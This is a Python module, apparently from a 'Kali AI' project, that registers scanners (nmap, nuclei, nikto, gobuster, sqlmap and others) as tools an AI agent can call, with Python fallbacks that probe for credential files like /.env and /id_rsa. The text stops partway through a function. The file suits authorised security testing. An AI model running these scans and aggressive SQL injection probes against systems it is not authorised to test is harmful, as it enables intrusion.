"""
Kali AI - Tool Registry
Central registry of ALL security tools the agent can use.
Each tool has a definition (metadata) and an executor function.
Stage 3: Real subprocess executors for 20+ Kali tools + terminal/browser launchers.
"""

from __future__ import annotations

import asyncio
import json
import logging
import os
import random
import shutil
import socket
import sys
import time
import xml.etree.ElementTree as ET
from datetime import datetime, timezone
from typing import Any, Callable, Awaitable
from urllib.parse import urlparse

logger = logging.getLogger(__name__)

from backend.models.schemas import (
    ToolDefinition, ToolCategory, ToolStatus, RiskLevel,
    ToolCallRequest, ToolCallResult,
)
from backend.services.ctf import (
    ctf_flag_hunt_executor, ctf_web_hunt_executor, ctf_triage_executor,
)
from backend.services.cve_intel import cve_lookup_executor
from backend.services.auth_diff import auth_diff_executor

# Type alias for tool executor functions
ToolExecutor = Callable[[dict[str, Any]], Awaitable[dict[str, Any]]]

# Keys that prove an executor produced usable data even when it also set an error.
_DATA_KEYS = (
    "ports", "technologies", "vulnerabilities", "findings", "alerts",
    "discovered_paths", "subdomains", "records", "stdout", "open_ports",
    "injectable_parameters", "cracked_credentials", "users", "shares", "evidence",
)


def _classify_tool_output(output: Any) -> tuple[bool, str]:
    """Return (failed, error) for an executor's return value.

    Executors describe their own outcome. Treating every dict as success made the
    agent blind to failures: it never retried with a fallback and told the user a
    scan had run when the tool had actually refused, timed out or found nothing to
    scan. Only an explicit failure (or an error with no data at all) counts here.
    """
    if not isinstance(output, dict):
        return False, ""
    error = str(output.get("error") or "")
    if output.get("success") is False:
        return True, error or "Tool reported failure."
    if error and not any(output.get(key) for key in _DATA_KEYS):
        return True, error
    return False, ""


class ToolRegistry:
    """
    Manages the set of tools available to the AI agent.
    Stores definitions (what Gemini sees) and executors (what actually runs).
    """

    def __init__(self) -> None:
        self._definitions: dict[str, ToolDefinition] = {}
        self._executors: dict[str, ToolExecutor] = {}

    def register(self, definition: ToolDefinition, executor: ToolExecutor) -> None:
        """Register a tool with its definition and executor."""
        self._definitions[definition.id] = definition
        self._executors[definition.id] = executor

    def get_definition(self, tool_id: str) -> ToolDefinition | None:
        return self._definitions.get(tool_id)

    def get_all_definitions(self) -> list[ToolDefinition]:
        return list(self._definitions.values())

    def tool_exists(self, tool_id: str) -> bool:
        return tool_id in self._definitions

    async def execute(self, request: ToolCallRequest, timeout: int = 120) -> ToolCallResult:
        """Execute a registered tool with timeout protection."""
        if request.tool_id not in self._executors:
            return ToolCallResult(
                tool_id=request.tool_id,
                success=False,
                error=f"Tool '{request.tool_id}' not found in registry.",
            )

        executor = self._executors[request.tool_id]
        start = time.monotonic()

        try:
            output = await asyncio.wait_for(executor(request.arguments), timeout=timeout)
            elapsed = time.monotonic() - start
            failed, error = _classify_tool_output(output)
            return ToolCallResult(
                tool_id=request.tool_id,
                success=not failed,
                output=output,
                error=error,
                execution_time=round(elapsed, 2),
            )
        except asyncio.TimeoutError:
            return ToolCallResult(
                tool_id=request.tool_id,
                success=False,
                error=f"Tool execution timed out after {timeout}s.",
                execution_time=float(timeout),
            )
        except Exception as e:
            elapsed = time.monotonic() - start
            return ToolCallResult(
                tool_id=request.tool_id,
                success=False,
                error=str(e),
                execution_time=round(elapsed, 2),
            )


# ──────────────────────────────────────────────
# NETWORK SCANNING HELPERS & FALLBACK ENGINE
# ──────────────────────────────────────────────

def _clean_target_for_network_scan(target: str) -> str:
    """Extract bare hostname or IP from target string, stripping scheme, path, and port."""
    t = (target or "").strip()
    if "://" in t:
        try:
            parsed = urlparse(t)
            t = parsed.hostname or t
        except Exception:
            pass
    # Strip path or trailing slashes
    t = t.split("/")[0]
    # Strip port if present (e.g. localhost:8000 -> localhost)
    if ":" in t and not t.startswith("["):
        parts = t.split(":")
        if len(parts) == 2 and parts[1].isdigit():
            t = parts[0]
    return t or "localhost"


COMMON_PORTS_QUICK: list[tuple[int, str]] = [
    (21, "ftp"), (22, "ssh"), (23, "telnet"), (25, "smtp"), (53, "dns"),
    (80, "http"), (110, "pop3"), (111, "rpcbind"), (135, "msrpc"), (139, "netbios-ssn"),
    (143, "imap"), (443, "https"), (445, "microsoft-ds"), (993, "imaps"), (995, "pop3s"),
    (1433, "ms-sql-s"), (1521, "oracle"), (3000, "http-dev"), (3306, "mysql"),
    (3389, "ms-wbt-server"), (5000, "http-dev"), (5432, "postgresql"), (5900, "vnc"),
    (6379, "redis"), (8000, "http-alt"), (8080, "http-proxy"), (8443, "https-alt"),
    (8888, "http-alt"), (9000, "cslistener"), (27017, "mongodb")
]

COMMON_PORTS_STANDARD: list[tuple[int, str]] = COMMON_PORTS_QUICK + [
    (7, "echo"), (20, "ftp-data"), (69, "tftp"), (79, "finger"), (88, "kerberos"),
    (102, "iso-tsap"), (113, "ident"), (119, "nntp"), (123, "ntp"), (137, "netbios-ns"),
    (138, "netbios-dgm"), (161, "snmp"), (162, "snmptrap"), (179, "bgp"), (389, "ldap"),
    (465, "smtps"), (514, "syslog"), (515, "printer"), (587, "submission"), (636, "ldaps"),
    (873, "rsync"), (990, "ftps"), (1080, "socks"), (1099, "rmiregistry"), (1194, "openvpn"),
    (1723, "pptp"), (1883, "mqtt"), (2049, "nfs"), (2082, "cpanel"), (2083, "cpanel-ssl"),
    (2086, "whm"), (2087, "whm-ssl"), (2181, "zookeeper"), (2375, "docker"), (2376, "docker-ssl"),
    (2379, "etcd"), (3128, "squid"), (3268, "globalcatLDAP"), (4369, "epmd"), (5672, "amqp"),
    (5985, "winrm-http"), (5986, "winrm-https"), (6000, "x11"), (6443, "k8s-api"), (7001, "weblogic"),
    (8008, "http-alt"), (8081, "http-alt"), (8088, "radan-http"), (8444, "https-alt"), (8500, "consul"),
    (9200, "elasticsearch"), (9300, "elasticsearch-cluster"), (9418, "git"), (9999, "abyss"),
    (11211, "memcached"), (15672, "rabbitmq-mgmt"), (28017, "mongodb-web")
]


async def _socket_port_scan(target: str, profile: str = "quick") -> list[dict[str, Any]]:
    """Perform real, non-blocking asynchronous TCP connect port scan on target."""
    host = _clean_target_for_network_scan(target)
    try:
        resolved_ip = socket.gethostbyname(host)
    except Exception:
        resolved_ip = host

    port_list = COMMON_PORTS_STANDARD if profile in ("standard", "service_detection") else COMMON_PORTS_QUICK

    def _sync_probe(port: int, svc: str) -> dict[str, Any] | None:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.2)
        try:
            res = s.connect_ex((resolved_ip, port))
            if res == 0:
                return {"port": port, "state": "open", "service": svc, "version": ""}
        except Exception:
            pass
        finally:
            s.close()
        return None

    loop = asyncio.get_running_loop()
    tasks = [loop.run_in_executor(None, _sync_probe, p, s) for p, s in port_list]
    try:
        results = await asyncio.wait_for(asyncio.gather(*tasks), timeout=3.0)
        return [r for r in results if r is not None]
    except Exception:
        return []


# ──────────────────────────────────────────────
# BUILT-IN PYTHON FALLBACK EXECUTORS  (Stage 1)
# Nothing here is simulated: each fallback runs a real probe from
# backend/services/python_scanner.py, which is why these are reported as
# ToolStatus.BUILTIN rather than ToolStatus.MOCK.
# ──────────────────────────────────────────────

def _os_guess_from_ports(ports: list[dict[str, Any]]) -> str:
    """Very rough OS hint from which ports are actually open."""
    nums = {p.get("port") for p in ports}
    if {135, 139, 445} & nums or 3389 in nums:
        return "Likely Windows (SMB/RDP exposed)"
    if {22, 111, 2049} & nums:
        return "Likely Linux/Unix (SSH/RPC/NFS exposed)"
    if 548 in nums:
        return "Likely macOS (AFP exposed)"
    return "Unknown"


async def _builtin_nmap(args: dict[str, Any]) -> dict[str, Any]:
    """Real TCP connect scan with banner grabbing (used when nmap is absent)."""
    from backend.services.python_scanner import tcp_port_scan

    raw_target = args.get("target", "localhost")
    profile = args.get("profile", "quick")
    target = _clean_target_for_network_scan(raw_target)
    start = time.monotonic()
    ports = await tcp_port_scan(target, profile=profile)
    elapsed = round(time.monotonic() - start, 2)
    return {
        "tool": "nmap",
        "mock": False,
        "engine": "python_tcp_connect",
        "target": target,
        "profile": profile,
        "ports": ports,
        "open_port_count": len(ports),
        "os_guess": _os_guess_from_ports(ports),
        "scan_time": f"{elapsed}s",
        "note": (
            "nmap binary not found - this was a real TCP connect scan with banner "
            "grabbing. Install nmap for -sV/-sC/OS fingerprinting: sudo apt install nmap"
        ),
    }




async def _builtin_whatweb(args: dict[str, Any]) -> dict[str, Any]:
    """Real HTTP fingerprinting (headers, generator, body signatures)."""
    from backend.services.python_scanner import base_url, detect_technologies, probe_http

    target = args.get("target", "localhost")
    url = base_url(target)
    probe = await probe_http(url)
    if probe["status"] == 0:
        return {
            "tool": "whatweb", "mock": False, "engine": "python_http",
            "target": target, "url": url, "technologies": [], "headers": {},
            "error": probe["error"] or "No HTTP response",
            "note": "whatweb is not installed and the target did not answer HTTP.",
        }
    keep = ("server", "x-powered-by", "via", "x-generator", "content-type", "x-aspnet-version")
    return {
        "tool": "whatweb", "mock": False, "engine": "python_http",
        "target": target, "url": probe["url"], "status": probe["status"],
        "technologies": detect_technologies(probe),
        "headers": {k: v for k, v in probe["headers"].items() if k.lower() in keep},
        "title": probe["title"], "generator": probe["generator"],
        "redirects": probe["redirects"],
        "raw": probe["body"][:1500],
    }




async def _builtin_nuclei(args: dict[str, Any]) -> dict[str, Any]:
    """Real misconfiguration/exposure checks in Nuclei's output shape."""
    from backend.services.python_scanner import (
        base_url, exposed_files, probe_http, security_header_findings,
    )

    target = args.get("target", "localhost")
    templates = args.get("templates", "default")
    url = base_url(target)
    probe = await probe_http(url)
    if probe["status"] == 0:
        return {
            "tool": "nuclei", "mock": False, "engine": "python_checks",
            "target": target, "templates_used": templates,
            "vulnerabilities": [], "total_requests": 1,
            "error": probe["error"] or "No HTTP response",
            "note": "nuclei is not installed and the target did not answer HTTP.",
        }

    vulnerabilities: list[dict[str, Any]] = []
    for finding in security_header_findings(probe):
        vulnerabilities.append({
            "template_id": "python-http-header-audit",
            "name": finding["name"],
            "severity": finding["severity"],
            "matched_at": probe["url"],
            "description": finding["description"],
        })

    high_paths = ("/.git/", "/.env", "/id_rsa", "/.ssh/", "/.aws/", "/actuator/heapdump")
    for hit in await exposed_files(url):
        if hit["status"] != 200 or not hit.get("confirmed"):
            continue
        vulnerabilities.append({
            "template_id": "python-exposed-file",
            "name": f"Exposed sensitive file: {hit['path']}",
            "severity": "high" if hit["path"].startswith(high_paths) else "medium",
            "matched_at": probe["url"].rstrip("/") + hit["path"],
            "description": (
                f"{hit['path']} is publicly readable (HTTP 200, {hit['size']} bytes). "
                f"First bytes: {hit.get('snippet', '')[:120]}"
            ),
        })

    return {
        "tool": "nuclei", "mock": False, "engine": "python_checks",
        "target": target, "templates_used": templates,
        "vulnerabilities": vulnerabilities,
        "total_requests": 1 + len(vulnerabilities),
        "scan_time": f"{probe['elapsed']}s",
        "note": (
            "nuclei binary not found - ran the built-in header and exposed-file checks. "
            "Install nuclei for the full CVE template set: sudo apt install nuclei"
        ),
    }




async def _builtin_nikto(args: dict[str, Any]) -> dict[str, Any]:
    """Real web-server hygiene checks in Nikto's output shape."""
    from backend.services.python_scanner import (
        base_url, exposed_files, probe_http, security_header_findings,
    )

    target = args.get("target", "localhost")
    url = base_url(target)
    probe = await probe_http(url)
    if probe["status"] == 0:
        return {
            "tool": "nikto", "mock": False, "engine": "python_checks",
            "target": target, "findings": [], "server": "",
            "error": probe["error"] or "No HTTP response",
            "note": "nikto is not installed and the target did not answer HTTP.",
        }

    findings: list[dict[str, Any]] = []
    for finding in security_header_findings(probe):
        findings.append({
            "id": "python-header-audit",
            "description": finding["name"],
            "detail": finding["description"],
            "severity": finding["severity"],
            "uri": "/",
            "method": "GET",
        })
    for hit in await exposed_files(url):
        if hit["status"] == 200 and hit.get("confirmed"):
            findings.append({
                "id": "python-exposed-file",
                "description": f"Sensitive file publicly readable: {hit['path']}",
                "detail": hit.get("snippet", ""),
                "severity": "high" if hit["path"].startswith(("/.git", "/.env", "/id_rsa")) else "medium",
                "uri": hit["path"],
                "method": "GET",
            })
        elif hit["status"] == 403:
            findings.append({
                "id": "python-restricted-file",
                "description": f"Path exists but returns 403: {hit['path']}",
                "detail": "The resource is present; check whether it should be reachable at all.",
                "severity": "informational",
                "uri": hit["path"],
                "method": "GET",
            })

    return {
        "tool": "nikto", "mock": False, "engine": "python_checks",
        "target": target, "url": probe["url"], "status": probe["status"],
        "findings": findings, "server": probe.get("server", ""),
        "scan_time": f"{probe['elapsed']}s",
        "note": "nikto binary not found - ran the built-in web hygiene checks instead.",
    }




async def _builtin_sslyze(args: dict[str, Any]) -> dict[str, Any]:
    """Real TLS handshake audit (protocols, cipher, certificate)."""
    from backend.services.python_scanner import tls_audit

    target = args.get("target", "localhost")
    host = _clean_target_for_network_scan(target)
    result = await tls_audit(host, 443)
    if not result["reachable"]:
        return {
            "tool": "sslyze", "mock": False, "engine": "python_tls",
            "target": host, "protocols": {}, "certificate": {},
            "vulnerabilities": {}, "cipher_suites": {"strong": [], "weak": []},
            "error": f"No TLS service answered on {host}:443",
            "note": "sslyze is not installed; the Python TLS auditor could not connect either.",
        }

    cert = result["certificate"]
    expired = bool(cert.get("expired"))
    self_signed = bool(cert.get("self_signed"))
    weak_protocols = [p for p, s in result["protocols"].items()
                      if s == "enabled" and p in ("SSLv3", "TLS 1.0", "TLS 1.1")]
    weak_ciphers = [c for c in result["ciphers"].values()
                    if any(t in c.upper() for t in ("RC4", "3DES", "DES", "NULL", "MD5"))]

    return {
        "tool": "sslyze", "mock": False, "engine": "python_tls",
        "target": host,
        "protocols": result["protocols"],
        "ciphers": result["ciphers"],
        "certificate": {
            "subject": cert.get("subject", ""),
            "issuer": cert.get("issuer", ""),
            "valid_from": cert.get("not_before", ""),
            "valid_until": cert.get("not_after", ""),
            "days_remaining": cert.get("days_remaining"),
            "self_signed": self_signed,
            "is_valid": not (expired or self_signed),
            "san": cert.get("san", []),
        },
        "vulnerabilities": {
            "expired_certificate": expired,
            "self_signed_certificate": self_signed,
            "weak_protocols": weak_protocols,
            "weak_ciphers": weak_ciphers,
        },
        "cipher_suites": {"strong": [c for c in result["ciphers"].values() if c not in weak_ciphers],
                          "weak": weak_ciphers},
        "note": "sslyze binary not found - used the built-in TLS auditor.",
    }




async def _builtin_zap(args: dict[str, Any]) -> dict[str, Any]:
    """Real passive web checks in ZAP's alert shape."""
    from backend.services.python_scanner import base_url, probe_http, security_header_findings

    target = args.get("target", "localhost")
    scan_type = args.get("scan_type", "passive")
    url = base_url(target)
    probe = await probe_http(url)
    if probe["status"] == 0:
        return {
            "tool": "owasp_zap", "mock": False, "engine": "python_passive",
            "target": target, "scan_type": scan_type, "alerts": [],
            "error": probe["error"] or "No HTTP response",
            "note": "ZAP is not installed and the target did not answer HTTP.",
        }

    alerts = [
        {
            "name": finding["name"],
            "risk": finding["severity"],
            "confidence": "high",
            "url": probe["url"],
            "description": finding["description"],
        }
        for finding in security_header_findings(probe)
    ]
    return {
        "tool": "owasp_zap", "mock": False, "engine": "python_passive",
        "target": target, "scan_type": scan_type, "url": probe["url"],
        "status": probe["status"], "alerts": alerts,
        "urls_crawled": 1 + len(probe["redirects"]),
        "scan_time": f"{probe['elapsed']}s",
        "note": (
            "ZAP is not installed - ran passive header/cookie checks. Active scanning "
            "needs ZAP: sudo apt install zaproxy"
        ),
    }




async def _builtin_gobuster(args: dict[str, Any]) -> dict[str, Any]:
    """Real wordlist content discovery (used when gobuster is absent)."""
    from backend.services.python_scanner import base_url, discover_content

    target = args.get("target", "localhost")
    url = base_url(target)
    start = time.monotonic()
    discovered = await discover_content(url)
    elapsed = round(time.monotonic() - start, 2)
    return {
        "tool": "gobuster", "mock": False, "engine": "python_content_discovery",
        "target": target, "url": url,
        "discovered_paths": discovered,
        "wordlist": "built-in",
        "scan_time": f"{elapsed}s",
        "note": "gobuster binary not found - used the built-in wordlist and HTTP probe.",
    }




# ──────────────────────────────────────────────
# REAL TOOL EXECUTORS  (Stage 2)
# These run actual binaries via subprocess.
# Used only when the binary is detected on PATH.
# ──────────────────────────────────────────────

async def _real_nmap(args: dict[str, Any]) -> dict[str, Any]:
    """Real Nmap scan via subprocess with auto-detected binary, -Pn flag, and unprivileged safety."""
    raw_target = args.get("target", "localhost")
    profile = args.get("profile", "quick")
    target = _clean_target_for_network_scan(raw_target)

    nmap_bin = _find_binary("nmap") or "nmap"

    # Always include -Pn so firewalled ICMP ping probes don't cause false negatives
    # On Windows without raw socket driver, -sT avoids Npcap privilege errors
    unprivileged_flags = ["-sT"] if sys.platform == "win32" else []

    # -sV --version-light keeps version detection (needed for real findings) while
    # staying fast enough for the quick profile.
    profiles = {
        "quick": ["-Pn", "-F", "-sV", "--version-light", "--open"],   # top 100 ports
        "standard": ["-Pn", "--top-ports", "1000", "-sV", "--version-light", "--open"] + unprivileged_flags,
        "service_detection": ["-Pn", "-sV", "--top-ports", "1000", "--open"] + unprivileged_flags,
    }
    nmap_flags = profiles.get(profile, profiles["quick"])

    cmd = [nmap_bin, "-oX", "-"] + nmap_flags + [target]
    start_time = time.monotonic()
    try:
        proc = await asyncio.create_subprocess_exec(
            *cmd,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=115)
        xml_output = stdout.decode(errors="replace")
        stderr_output = stderr.decode(errors="replace")
    except Exception as e:
        logger.warning("Failed executing nmap binary '%s': %s. Falling back to socket engine.", nmap_bin, e)
        return await _builtin_nmap(args)

    elapsed = round(time.monotonic() - start_time, 2)
    ports = []
    os_guess = "Unknown"
    try:
        root = ET.fromstring(xml_output)
        for host in root.findall("host"):
            for port_el in host.findall(".//port"):
                state_el = port_el.find("state")
                svc_el = port_el.find("service")
                if state_el is not None and state_el.get("state") in ("open", "filtered"):
                    ports.append({
                        "port": int(port_el.get("portid", 0)),
                        "state": state_el.get("state", ""),
                        "service": svc_el.get("name", "") if svc_el is not None else "",
                        "version": f"{svc_el.get('product', '')} {svc_el.get('version', '')}".strip() if svc_el is not None else "",
                    })
            os_el = host.find(".//osmatch")
            if os_el is not None:
                os_guess = os_el.get("name", "Unknown")
    except ET.ParseError:
        pass

    # An empty nmap result is ambiguous: the host may be filtered, nmap may lack
    # privileges, or the XML parse may have failed. Verify with a real TCP connect
    # scan before telling the user the target has no open ports.
    if not ports:
        logger.info("Nmap returned no ports for %s; cross-verifying with a TCP connect scan.", target)
        from backend.services.python_scanner import tcp_port_scan
        fallback_ports = await tcp_port_scan(target, profile=profile)
        if fallback_ports:
            ports = fallback_ports

    return {
        "tool": "nmap",
        "mock": False,
        "target": target,
        "profile": profile,
        "ports": ports,
        "os_guess": os_guess,
        "scan_time": f"{elapsed}s",
        "raw_xml": xml_output[:4000],
        "stderr": stderr_output[:500],
    }


async def _real_whatweb(args: dict[str, Any]) -> dict[str, Any]:
    """Real WhatWeb scan via subprocess."""
    target = args.get("target", "localhost")
    url = target if target.startswith("http") else f"http://{target}"

    cmd = ["whatweb", "--log-json=-", "--quiet", url]
    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=55)
    raw = stdout.strip()
    if code != 0 and not raw:
        logger.warning("whatweb failed (%s); using the Python fingerprint engine.", stderr[:200])
        return await _builtin_whatweb(args)

    technologies = []
    headers = {}
    try:
        for line in raw.splitlines():
            line = line.strip()
            if not line:
                continue
            entries = json.loads(line)
            if isinstance(entries, list):
                for entry in entries:
                    for plugin_name, plugin_data in entry.get("plugins", {}).items():
                        version = ""
                        if isinstance(plugin_data, dict):
                            versions = plugin_data.get("version", [])
                            version = versions[0] if versions else ""
                        technologies.append({
                            "name": plugin_name,
                            "version": version,
                            "category": "Detected",
                        })
                    for hdr_entry in entry.get("plugins", {}).get("HTTPServer", {}).get("string", []):
                        headers["Server"] = hdr_entry
    except (json.JSONDecodeError, KeyError):
        pass

    if not technologies:
        # whatweb parsed nothing usable - run the real Python fingerprint rather
        # than reporting an empty technology list for a live host.
        fallback = await _builtin_whatweb(args)
        if fallback.get("technologies"):
            return fallback

    return {
        "tool": "whatweb",
        "mock": False,
        "target": target,
        "technologies": technologies,
        "headers": headers,
        "raw": raw[:2000],
    }


async def _real_nuclei(args: dict[str, Any]) -> dict[str, Any]:
    """Real Nuclei vulnerability scan via subprocess."""
    target = args.get("target", "localhost")
    templates = args.get("templates", "default")
    url = target if target.startswith("http") else f"http://{target}"

    template_map = {
        "default": [],
        "cves": ["-t", "cves/"],
        "misconfigurations": ["-t", "misconfigurations/"],
        "exposures": ["-t", "exposures/"],
    }
    t_flags = template_map.get(templates, [])

    # nuclei v3 replaced -json-export with -jsonl (v2 accepts -jsonl as well).
    cmd = ["nuclei", "-u", url, "-jsonl", "-silent", "-nc"] + t_flags
    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=175)
    raw = stdout
    if code != 0 and not raw.strip():
        logger.warning("nuclei failed (%s); running the built-in checks.", stderr[:200])
        return await _builtin_nuclei(args)

    vulnerabilities = []
    total_requests = 0
    for line in raw.splitlines():
        line = line.strip()
        if not line:
            continue
        try:
            finding = json.loads(line)
            vulnerabilities.append({
                "template_id": finding.get("template-id", ""),
                "name": finding.get("info", {}).get("name", ""),
                "severity": finding.get("info", {}).get("severity", "informational"),
                "matched_at": finding.get("matched-at", url),
                "description": finding.get("info", {}).get("description", ""),
            })
            total_requests += 1
        except json.JSONDecodeError:
            pass

    if not vulnerabilities and not raw.strip():
        return await _builtin_nuclei(args)

    return {
        "tool": "nuclei",
        "mock": False,
        "target": target,
        "templates_used": templates,
        "vulnerabilities": vulnerabilities,
        "total_requests": total_requests,
        "raw": raw[:3000],
    }


# ──────────────────────────────────────────────
# REAL EXECUTORS — Stage 3 (all remaining tools)
# ──────────────────────────────────────────────

async def _run_tool_subprocess(
    cmd: list[str],
    timeout: int = 120,
    input_data: bytes | None = None,
) -> tuple[str, str, int]:
    """Generic subprocess runner delegating to the shared process runner."""
    from backend.services.process_runner import run_argv

    res = await run_argv(cmd, timeout=timeout, input_data=input_data)
    if res.timed_out:
        return ("", f"Command timed out after {timeout}s", -1)
    if res.error and res.exit_code == -1:
        return (res.stdout, res.stderr or res.error, -1)
    return (res.stdout, res.stderr, res.exit_code)


# ── Nikto ──────────────────────────────────────────────────────────────────────

async def _real_nikto(args: dict[str, Any]) -> dict[str, Any]:
    """Real Nikto web server scan."""
    target = args.get("target", "localhost")
    url = target if target.startswith("http") else f"http://{target}"
    start = time.monotonic()
    cmd = ["nikto", "-h", url, "-Format", "txt", "-nointeractive"]
    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=180)
    elapsed = round(time.monotonic() - start, 2)
    findings = []
    for line in stdout.splitlines():
        line = line.strip()
        if line.startswith("+") and len(line) > 2:
            # Strip leading "+" and optional OSVDB-XXXX:
            desc = line.lstrip("+ ").strip()
            findings.append({"description": desc, "uri": "/", "method": "GET", "id": "nikto"})
    if not findings and code != 0:
        logger.warning("nikto failed (%s); running the built-in web checks.", stderr[:200])
        return await _builtin_nikto(args)

    return {
        "tool": "nikto", "mock": False, "target": target,
        "findings": findings, "stdout": stdout[:3000], "stderr": stderr[:500],
        "scan_time": f"{elapsed}s", "exit_code": code,
    }


async def _builtin_nikto_real_fallback(args: dict[str, Any]) -> dict[str, Any]:
    """Nikto built-in fallback + try real binary."""
    if _find_binary("nikto"):
        return await _real_nikto(args)
    return await _builtin_nikto(args)


# ── Gobuster ───────────────────────────────────────────────────────────────────

GOBUSTER_WORDLISTS_LINUX = [
    "/usr/share/wordlists/dirb/common.txt",
    "/usr/share/wordlists/dirbuster/directory-list-2.3-small.txt",
    "/usr/share/seclists/Discovery/Web-Content/common.txt",
]

def _pick_wordlist(size: str = "common") -> str:
    for wl in GOBUSTER_WORDLISTS_LINUX:
        if os.path.exists(wl):
            return wl
    return "/usr/share/wordlists/dirb/common.txt"  # fallback even if missing


async def _real_gobuster(args: dict[str, Any]) -> dict[str, Any]:
    """Real Gobuster directory brute-force scan with soft-404 wildcard detection."""
    import random
    import re as _re
    from backend.services.python_scanner import base_url, http_request

    target = args.get("target", "localhost")
    url = target if target.startswith("http") else base_url(target)
    wordlist = _pick_wordlist(args.get("wordlist", "common"))
    start = time.monotonic()

    # Probe a nonexistent random path first to avoid wildcard / SPA catch-all false positives.
    baseline = await http_request(f"{url.rstrip('/')}/kaliai-wildcard-{random.randint(100000, 999999)}", timeout=6.0)
    wildcard_len = baseline["body_len"] if baseline.get("status") == 200 else -1

    cmd = ["gobuster", "dir", "-u", url, "-w", wordlist, "-q", "--no-error", "-t", "25"]
    if wildcard_len > 0:
        cmd.extend(["--exclude-length", str(wildcard_len)])

    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=180)
    elapsed = round(time.monotonic() - start, 2)
    discovered = []
    for line in stdout.splitlines():
        line = line.strip()
        if not line or line.startswith("=") or line.startswith("/usr"):
            continue
        # Lines look like: /admin                (Status: 302) [Size: 0]
        m = _re.match(r"(/\S*)\s+\(Status:\s*(\d+)\)(?:\s+\[Size:\s*(\d+)\])?", line)
        if m:
            status = int(m.group(2))
            size = int(m.group(3)) if m.group(3) else 0
            if wildcard_len > 0 and status == 200 and abs(size - wildcard_len) <= 80:
                continue
            discovered.append({
                "path": m.group(1),
                "status": status,
                "size": size,
            })
    if not discovered and code != 0:
        logger.warning("gobuster failed (%s); running built-in content discovery.", stderr[:200])
        return await _builtin_gobuster(args)

    return {
        "tool": "gobuster", "mock": False, "target": target,
        "url": url,
        "discovered_paths": discovered, "wordlist": wordlist,
        "soft_404_filtered": wildcard_len > 0,
        "wildcard_size": wildcard_len if wildcard_len > 0 else None,
        "stdout": stdout[:2000], "stderr": stderr[:500],
        "scan_time": f"{elapsed}s",
    }


# ── SSLyze ─────────────────────────────────────────────────────────────────────

async def _real_sslyze(args: dict[str, Any]) -> dict[str, Any]:
    """Real SSLyze TLS analysis."""
    target = args.get("target", "localhost")
    host = target.replace("https://", "").replace("http://", "").split("/")[0]
    start = time.monotonic()
    cmd = ["sslyze", "--regular", "--json_out=-", host]
    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=120)
    elapsed = round(time.monotonic() - start, 2)
    protocols: dict[str, str] = {}
    cert_info: dict[str, Any] = {}
    vulns: dict[str, Any] = {}
    try:
        data = json.loads(stdout)
        for server_scan in data.get("server_scan_results", []):
            result = server_scan.get("scan_result", {})
            for proto in ["ssl_2_0_cipher_suites", "ssl_3_0_cipher_suites",
                          "tls_1_0_cipher_suites", "tls_1_1_cipher_suites",
                          "tls_1_2_cipher_suites", "tls_1_3_cipher_suites"]:
                cs = result.get(proto, {})
                if cs:
                    name = proto.replace("_cipher_suites", "").replace("_", ".").upper()
                    name = name.replace("TLS.", "TLS ").replace("SSL.", "SSL ")
                    accepted = cs.get("result", {}).get("accepted_cipher_suites", [])
                    protocols[name] = "enabled" if accepted else "disabled"
            cert_res = result.get("certificate_info", {})
            if cert_res:
                chain = cert_res.get("result", {}).get("certificate_deployments", [{}])
                if chain:
                    leaf = chain[0].get("received_certificate_chain", [{}])
                    if leaf:
                        subj = leaf[0].get("subject", {})
                        cert_info = {
                            "subject": str(subj),
                            "is_valid": not chain[0].get("verified_chain_has_legacy_symantec_anchor", False),
                        }
        heartbleed = result.get("heartbleed", {}).get("result", {}).get("is_vulnerable_to_heartbleed", False)
        vulns = {"heartbleed": heartbleed}
    except Exception:
        pass
    return {
        "tool": "sslyze", "mock": False, "target": target,
        "protocols": protocols, "certificate": cert_info,
        "vulnerabilities": vulns, "stdout": stdout[:2000], "stderr": stderr[:500],
        "scan_time": f"{elapsed}s",
    }


# ── SQLMap ─────────────────────────────────────────────────────────────────────

async def _real_sqlmap(args: dict[str, Any]) -> dict[str, Any]:
    """Real SQLMap SQL injection scan with professional-grade defaults."""
    target = args.get("target", "localhost")
    url = target if target.startswith("http") else f"http://{target}"
    flags = args.get("flags", [])
    if isinstance(flags, str):
        flags = flags.split()
    safe_flags: list[str] = []
    for tok in flags:
        t = str(tok)
        if any(c in t for c in ("\n", "\r", "\x00")) or t.startswith("--eval"):
            continue
        safe_flags.append(t)
    flags = safe_flags
    start = time.monotonic()

    # Check if sqlmap is actually installed
    if not _find_binary("sqlmap"):
        # sqlmap is missing, but the target can still be tested for real.
        logger.info("sqlmap not found; running the built-in SQL injection probes.")
        return await _builtin_sqlmap(args)

    # Professional pentest defaults: --level=3 covers more injection points,
    # --risk=2 enables time-based blind, --forms auto-tests HTML forms,
    # --crawl=2 spiders the site to find injectable endpoints.
    import tempfile
    sqlmap_out_dir = tempfile.mkdtemp(prefix="kali_ai_sqlmap_")
    cmd = [
        "sqlmap", "-u", url, "--batch",
        "--level=3", "--risk=2",
        "--forms", "--crawl=2",
        f"--output-dir={sqlmap_out_dir}",
        "--threads=4",
        "--random-agent",
    ] + flags
    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=300)
    elapsed = round(time.monotonic() - start, 2)

    injectable = []
    databases = []
    for line in stdout.splitlines():
        lower = line.lower()
        if "is vulnerable" in lower or ("parameter" in lower and "injectable" in lower):
            injectable.append(line.strip())
        if "available databases" in lower or line.strip().startswith("[*]"):
            databases.append(line.strip())

    # Determine if any real SQLi was found
    sqli_confirmed = bool(injectable) or "sqlmap identified" in stdout.lower()

    return {
        "tool": "sqlmap", "mock": False, "target": target,
        "sqli_confirmed": sqli_confirmed,
        "injectable_parameters": injectable,
        "databases_found": databases[:20],
        "stdout": stdout[:4000], "stderr": stderr[:500],
        "scan_time": f"{elapsed}s", "exit_code": code,
    }


async def _builtin_sqlmap(args: dict[str, Any]) -> dict[str, Any]:
    """Real, dependency-free SQL injection detection (used when sqlmap is absent)."""
    from backend.services.python_scanner import base_url, sqli_probe

    target = args.get("target", "localhost")
    url = base_url(target) if "?" not in str(target) else str(target)
    if not str(target).startswith(("http://", "https://")):
        url = f"http://{target}"
    start = time.monotonic()
